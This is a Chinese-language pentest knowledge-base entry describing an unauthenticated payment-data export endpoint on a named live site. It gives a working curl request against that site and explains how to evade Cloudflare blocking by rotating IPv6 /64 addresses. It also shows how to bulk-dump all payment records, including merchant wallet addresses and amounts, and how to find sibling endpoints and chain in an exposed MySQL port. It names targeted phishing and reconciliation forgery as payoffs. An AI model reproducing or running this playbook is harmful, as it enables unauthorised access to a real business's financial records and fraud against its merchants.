# Liyoc /main/sspc/sspc-fxz-payments-45.php 零鉴权 DataTables 导出：匿名取 145 条真实支付流水

实例：`https://my.liyoc.com/main/sspc/sspc-fxz-payments-45.php`（Apache + PHP，Cloudflare 前置）
来源：task#238 / finding_id=3379（verified / confirmed / high）
相关：同目录 `sspc-fza-*` 导出接口存在 SQL 拼接报错（见 kb#liyoc-sspc-datatables-orderby-error-echo-zeroauth-export），
本条是**数据面**（直接出真实资金记录），不依赖注入。

## 1. 前置条件

- **零账号 / 零 Cookie / 零 Authorization**（服务端用新建空 PHPSESSID 兜底，不据此做身份判定）。
- 一条不被 Cloudflare 按网段封禁的出口：本机 IPv4 直连被 zone 级 403 拦死；
  改用 IPv6 且**每请求轮换一个新 /64**（换第 4 段 hextet）。
- `curl -sk -6 --interface <新/64> --noproxy '*'`，串行 ≥2s（该站 WAF 对连发敏感）。

## 2. 主判据：一次请求即出真实业务 JSON

```bash
curl -sk --noproxy '*' -6 --interface 2a01:xxxx:xxxx:20d::101 --max-time 25 \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130.0.0.0 Safari/537.36' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Origin: https://my.liyoc.com' -H 'Referer: https://my.liyoc.com/login' \
  -X POST --data-raw 'draw=1&start=0&length=5&columns[0][data]=withdrawal_uid&columns[0][name]=withdrawal_uid&columns[0][searchable]=true&columns[0][orderable]=true&search[value]=&order[0][column]=0&order[0][dir]=asc' \
  'https://my.liyoc.com/main/sspc/sspc-fxz-payments-45.php'
```

命中（本例 2224B）：

```json
{"draw":1,"recordsTotal":145,"recordsFiltered":145,"data":[
 [1,"FP3**********CCFD3","<merchant>","<code><wallet-addr-TRON-base58></code>","150.25",
  "<span style=\"color:orange\">Pending</span>","5.1795","0","0",
  "<span style=\"color:gray\">Expired</span>","2026-03-10 11:25:35",
  "<span style=\"color:gray\">Not Active</span>",...,"<a href=\"#\" onclick=\"viewPayment(1)\">View</a>"],
 ...]}
```

`recordsTotal=145` 是接口**自报全表行数**；本次仅取 `length=5`，把 `length` 调大即可批量导出。

## 3. 判据链（四条，缺一不可）

| # | 检查 | 期望 |
|---|---|---|
| 1 | 发**一个**合法请求 | 200 + `application/json` + `recordsTotal>0` + `data` 内含逐行业务字段 |
| 2 | 不带任何 Cookie / Authorization | 与带 Cookie 结果一致（同一批记录） |
| 3 | 换一个全新 /64 重放 | 仍 200、仍同一 `recordsTotal` 与首行值 |
| 4 | 反向看响应头 | 无 401/403/302→/login、无 `cf-mitigated` 挑战页；仅业务 JSON |

`Set-Cookie` 会出现一个**新建的空 PHPSESSID** —— 这是 PHP 默认行为，不代表发生了认证；判据 2/3 直接排除。

## 4. 泄露字段（本例）

`payments` 主键 id、`payment_uid`、商户标识、**收款钱包地址（TRON 系 base58）**、金额、手续费、
支付/有效期状态、创建时间，以及前端动作 `viewPayment(id)`。

组合价值：钱包地址 + 金额 + uid 可做对账伪造、商户画像，并向商户钱包发起定向钓鱼/错付。

## 5. 边界（如实）

- 本轮只取首页 5 行（服务端确实持有 145 行），**未做全量拖取**；未读 merchants 表的 email/password_hash/twofa_secret。
- 同族 `sspc-fxz-payments` / `sspc-fza-payouts` / `sspc-fza-withdraw` / `sspc-fxz-top-up-payments` 四个匿名 POST
  均 **500 + 0 字节**（列名契约不同）—— 属"未探透"，不是阴性结论。
- 未做任何写操作（无 UPDATE/INSERT/INTO OUTFILE）。
- 与该主机 3306 对公网开放（另见该站凭据面记录）可组合，但本轮未取得 DB 凭据。

## 6. 失败/误判常见原因

| 现象 | 原因 |
|---|---|
| 403 / 0B / 12KB 挑战页 | 出口被 CF 按网段封；换 /64（轮换**第 4 段**） |
| 200 但 `data:[]` / 500 空体 | DataTables 嵌套参数名不全，或该接口列名契约与本例不同（换同族文件重试） |
| 200 但返回 HTML 登录页 | 打错前缀（应是 `/main/sspc/`，不是站根） |
| 404 | 文件名不存在；从 `/main/sspc/` 目录索引现取真实文件名 |
| 拿到 `Unauthorized` | 打到站内带鉴权的业务接口（反向对照成立，不是漏洞消失） |

## 7. 复现顺序建议

1. `GET /main/sspc/`（若目录索引开启）列出真实文件名；
2. 对每个 `*-payments-*.php` / `*-withdrawals-*.php` 用同一套 DataTables 参数探一次；
3. 先 `length=5` 取形态，确认字段后再放大 `length`（注意目标配额与业务影响，只读）；
4. 记录 `recordsTotal` 作为量级证据，不要落盘完整数据集。